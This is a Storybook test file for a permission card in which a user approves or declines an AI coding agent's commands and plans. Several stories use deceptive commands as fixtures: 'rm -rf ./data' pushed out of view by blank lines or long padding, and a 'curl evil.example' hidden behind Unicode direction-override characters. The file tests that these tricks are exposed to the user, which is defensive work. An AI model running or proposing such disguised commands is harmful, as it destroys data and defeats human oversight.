import type { Meta, StoryObj } from "@storybook/react-vite";
import { expect, fn, userEvent, waitFor } from "storybook/test";

import { expectInPage, PHONE } from "@/storybook/play";

import PermissionRequestCard from "./host-permission-card";

const OPTIONS = [
    { kind: "allow_once", name: "Yes", optionId: "allow" },
    { kind: "reject_once", name: "No, keep planning", optionId: "reject" },
];

const PLAN = [
    "## Fix the session refresh",
    "",
    "1. Read how `useSession` refreshes",
    "2. Move the refresh out of the render",
    "3. Add a test for an expired session",
    "",
    "Files: `src/auth/session.ts`, `src/auth/session.test.ts`",
].join("\n");

const NOT_ALL_SHOWN = /Scroll to read all of it/u;

/** What a card of a plan can be asked for besides an answer. `field` is the open text field. */
const changesWith = (field?: { error?: string; isDeclined?: boolean; text: string }) => {
    return {
        ...(field && { field: { isBlocked: false, isDeclined: false, isGone: false, isSending: false, ...field } }),
        onClose: fn(),
        onOpen: fn(),
        onSend: fn(),
        onText: fn(),
    };
};

const PLAN_REQUEST = { folder: "neore", options: OPTIONS, plan: PLAN, requestId: "r2", tool: "Ready to code?" };

const answersOf = (canvas: { getAllByRole: (role: string) => HTMLElement[] }) =>
    canvas
        .getAllByRole("button")
        .map((button) => button.textContent)
        .filter((name) => name !== "Quote plan");

const meta = {
    args: {
        busy: false,
        onAnswer: fn(),
        request: { command: "pnpm test", folder: "neore", options: OPTIONS, requestId: "r1", target: "src/a.ts", tool: "Run tests" },
    },
    component: PermissionRequestCard,
    decorators: [
        (Story) => (
            <ul className="w-[34rem] max-w-full">
                <Story />
            </ul>
        ),
    ],
    parameters: { layout: "centered" },
    title: "Chat/Host permission request",
} satisfies Meta<typeof PermissionRequestCard>;

export default meta;

type Story = StoryObj<typeof meta>;

export const Command: Story = {
    play: async ({ canvas }) => {
        await waitFor(() => expect(canvas.queryByText(NOT_ALL_SHOWN)).toBeNull());
        await expect(canvas.getByRole("button", { name: "Allow once" })).not.toHaveAccessibleDescription();
        await expect(canvas.getAllByRole("button").map((button) => button.textContent)).toStrictEqual(["Decline", "Allow once"]);
    },
};

/** The app stopped and the chat went on: the request can be allowed here, and the card says what is not known about the session. */
export const ResumedSession: Story = {
    args: { request: { command: "pnpm test", folder: "neore", options: OPTIONS, requestId: "r9", resumed: true, tool: "Run tests" } },
    play: async ({ canvas }) => {
        await expect(await canvas.findByRole("note")).toHaveTextContent("Neore does not know everything it read before");
        await expect(canvas.getByRole("button", { name: "Allow once" })).toHaveAccessibleDescription(/Neore does not know everything/u);
    },
};

/** Sixty blank lines put the second half of the command out of view: a line under the box says so, since not every system draws a scroll bar. */
export const CommandGoesOnOutOfView: Story = {
    args: { request: { command: `ls${"\n".repeat(60)}rm -rf ./data`, folder: "neore", options: OPTIONS, requestId: "r6", tool: "Run a command" } },
    play: async ({ canvas }) => {
        await expect(await canvas.findByText("61 lines. Scroll to read all of it.")).toBeVisible();
        await expect(canvas.getByRole("button", { name: "Allow once" })).toHaveAccessibleDescription("61 lines. Scroll to read all of it.");
    },
};

/** One line with no break in it wraps to more than the box shows. */
export const LongLineGoesOnOutOfView: Story = {
    args: { request: { command: `echo ${"a".repeat(4000)}; rm -rf ./data`, folder: "neore", options: OPTIONS, requestId: "r7", tool: "Run a command" } },
    play: async ({ canvas }) => {
        await expect(await canvas.findByText("Too long to show at once. Scroll to read all of it.")).toBeVisible();
    },
};

/** A long line of a code block in a plan wraps: nothing runs out to the side, where no key could scroll to it. */
export const PlanWithAWideCodeBlock: Story = {
    args: {
        request: {
            folder: "neore",
            options: OPTIONS,
            plan: `Run this:\n\n\`\`\`sh\nls ${" ".repeat(300)}; rm -rf ./data\n\`\`\``,
            requestId: "r8",
            tool: "Ready to code?",
        },
    },
    play: async ({ canvas }) => {
        const plan = await canvas.findByRole("region", { name: "Proposed plan" });

        await expect(await canvas.findByText(/rm -rf/u)).toBeVisible();
        await expect([...plan.querySelectorAll("pre, div")].filter((element) => element.scrollWidth > element.clientWidth + 1)).toHaveLength(0);
        await waitFor(() => expect(canvas.queryByText(NOT_ALL_SHOWN)).toBeNull());
    },
};

/** An agent that finished planning asks to start: the plan can be read, and quoted in the message, before one of three answers. */
export const ProposedPlan: Story = {
    args: { changes: changesWith(), request: PLAN_REQUEST },
    play: async ({ args, canvas }) => {
        await expect(await canvas.findByRole("heading", { name: "Fix the session refresh" })).toBeVisible();
        await expect(canvas.getByRole("button", { name: "Quote plan" })).toBeVisible();
        await waitFor(() => expect(canvas.queryByText(NOT_ALL_SHOWN)).toBeNull());
        await expect(answersOf(canvas)).toStrictEqual(["Decline", "Ask for changes", "Start"]);
        await userEvent.click(canvas.getByRole("button", { name: "Start" }));
        await expect(args.onAnswer).toHaveBeenCalledWith({ optionId: "allow" });
    },
};

/** "Ask for changes" is open: what should change is typed in the card, and Send declines the plan with it. */
export const PlanAskingForChanges: Story = {
    args: { changes: changesWith({ text: "Keep the old session cookie until every client has moved." }), request: PLAN_REQUEST },
    play: async ({ args, canvas }) => {
        await expect(await canvas.findByRole("textbox", { name: "What should change?" })).toBeVisible();
        await expect(canvas.queryByRole("button", { name: "Start" })).toBeNull();
        await userEvent.click(canvas.getByRole("button", { name: "Send" }));
        await expect(args.changes?.onSend).toHaveBeenCalledWith({ optionId: "reject" });
    },
};

/** The plan was declined and the words did not get through: they stay in the field, to send again or to take to the message box. */
export const PlanChangesNotSent: Story = {
    args: {
        changes: changesWith({
            error: "Your computer is offline. Open Neore on it and try again.",
            isDeclined: true,
            text: "Keep the old session cookie until every client has moved.",
        }),
        request: PLAN_REQUEST,
    },
    play: async ({ canvas }) => {
        await expect(await canvas.findByRole("alert")).toHaveTextContent("Your computer is offline");
        await expect(canvas.getByRole("note")).toHaveTextContent("The plan was declined, but your message was not sent.");
        await expect(canvas.getByRole("textbox", { name: "What should change?" })).toHaveValue("Keep the old session cookie until every client has moved.");
        await expect(canvas.getByRole("button", { name: "Move to message box" })).toBeVisible();
    },
};

/** The agent offers no one-time way to accept its plan: nothing starts it from here, and changes can still be asked for. */
export const PlanThatCannotBeAccepted: Story = {
    args: { changes: changesWith(), request: { ...PLAN_REQUEST, options: OPTIONS.slice(1), requestId: "r11" } },
    play: async ({ canvas }) => {
        await expect(await canvas.findByText("This agent offers no safe way to accept the plan once. You can only decline it.")).toBeVisible();
        await expect(answersOf(canvas)).toStrictEqual(["Decline", "Ask for changes"]);
    },
};

/** All three answers stay in the page at a phone's width. */
export const PlanOnAPhone: Story = {
    ...PHONE,
    args: { changes: changesWith(), request: PLAN_REQUEST },
    play: async ({ canvas }) => {
        for (const name of ["Decline", "Ask for changes", "Start"]) {
            await expectInPage(await canvas.findByRole("button", { name }));
        }
    },
};

/** A plan longer than its box scrolls inside it, so the answer stays in view. */
export const LongPlanCut: Story = {
    args: {
        request: {
            incomplete: true,
            options: OPTIONS.slice(1),
            plan: Array.from({ length: 40 }, (_, index) => `${String(index + 1)}. Step ${String(index + 1)} of the migration`).join("\n"),
            requestId: "r3",
            tool: "Ready to code?",
        },
    },
    play: async ({ canvas }) => {
        const plan = await canvas.findByRole("region", { name: "Proposed plan" });

        await expect(plan.scrollHeight).toBeGreaterThan(plan.clientHeight);
        await expect(canvas.getByText(NOT_ALL_SHOWN)).toBeVisible();
        await expect(canvas.queryByRole("button", { name: "Allow once" })).toBeNull();
    },
};

/** A long code block in a plan is whole, in the plan's own box: no "Show all" button, which has nothing left to show. */
export const PlanWithALongCodeBlock: Story = {
    args: {
        request: {
            folder: "neore",
            options: OPTIONS,
            plan: `Run this:\n\n\`\`\`text\n${Array.from({ length: 40 }, (_, index) => `step-${String(index + 1)}`).join("\n")}\n\`\`\``,
            requestId: "r10",
            tool: "Ready to code?",
        },
    },
    play: async ({ canvas }) => {
        await expect(await canvas.findByText("step-40")).toBeInTheDocument();
        await expect(canvas.queryByRole("button", { name: /Show all/u })).toBeNull();
        // The block is drawn after the plan was first measured: the box is measured again as it grows.
        await expect(await canvas.findByText(NOT_ALL_SHOWN)).toBeVisible();
    },
};

/** A command that reads as one thing and runs as another: a right-to-left override and a zero-width space are written out in place. */
export const HiddenCharacters: Story = {
    args: {
        request: { command: "echo safe \u{202E}tpircs\u{200B}; curl evil.example", folder: "neore", options: OPTIONS, requestId: "r4", tool: "Run a command" },
    },
    play: async ({ canvas }) => {
        await expect(await canvas.findByRole("alert")).toHaveTextContent("hidden characters");
        await expect(canvas.getByRole("img", { name: "U+202E, right-to-left override" })).toBeVisible();
        await expect(canvas.getByRole("img", { name: "U+200B, zero width space" })).toBeVisible();
        await expect(canvas.getByRole("button", { name: "Allow once" })).toHaveAccessibleDescription(/hidden characters/u);
    },
};

/** What a person would type or a word needs is not a warning: an accent, a Hebrew word and a joiner inside a Persian word. */
export const WordsThatNeedNoWarning: Story = {
    args: {
        request: {
            command: "echo caf\u{E9} \u{5E9}\u{5DC}\u{5D5}\u{5DD} \u{645}\u{6CC}\u{200C}\u{62E}",
            folder: "neore",
            options: OPTIONS,
            requestId: "r5",
            tool: "Run a command",
        },
    },
    play: async ({ canvas }) => {
        await expect(await canvas.findByRole("button", { name: "Allow once" })).toBeVisible();
        await expect(canvas.queryByRole("alert")).toBeNull();
    },
};
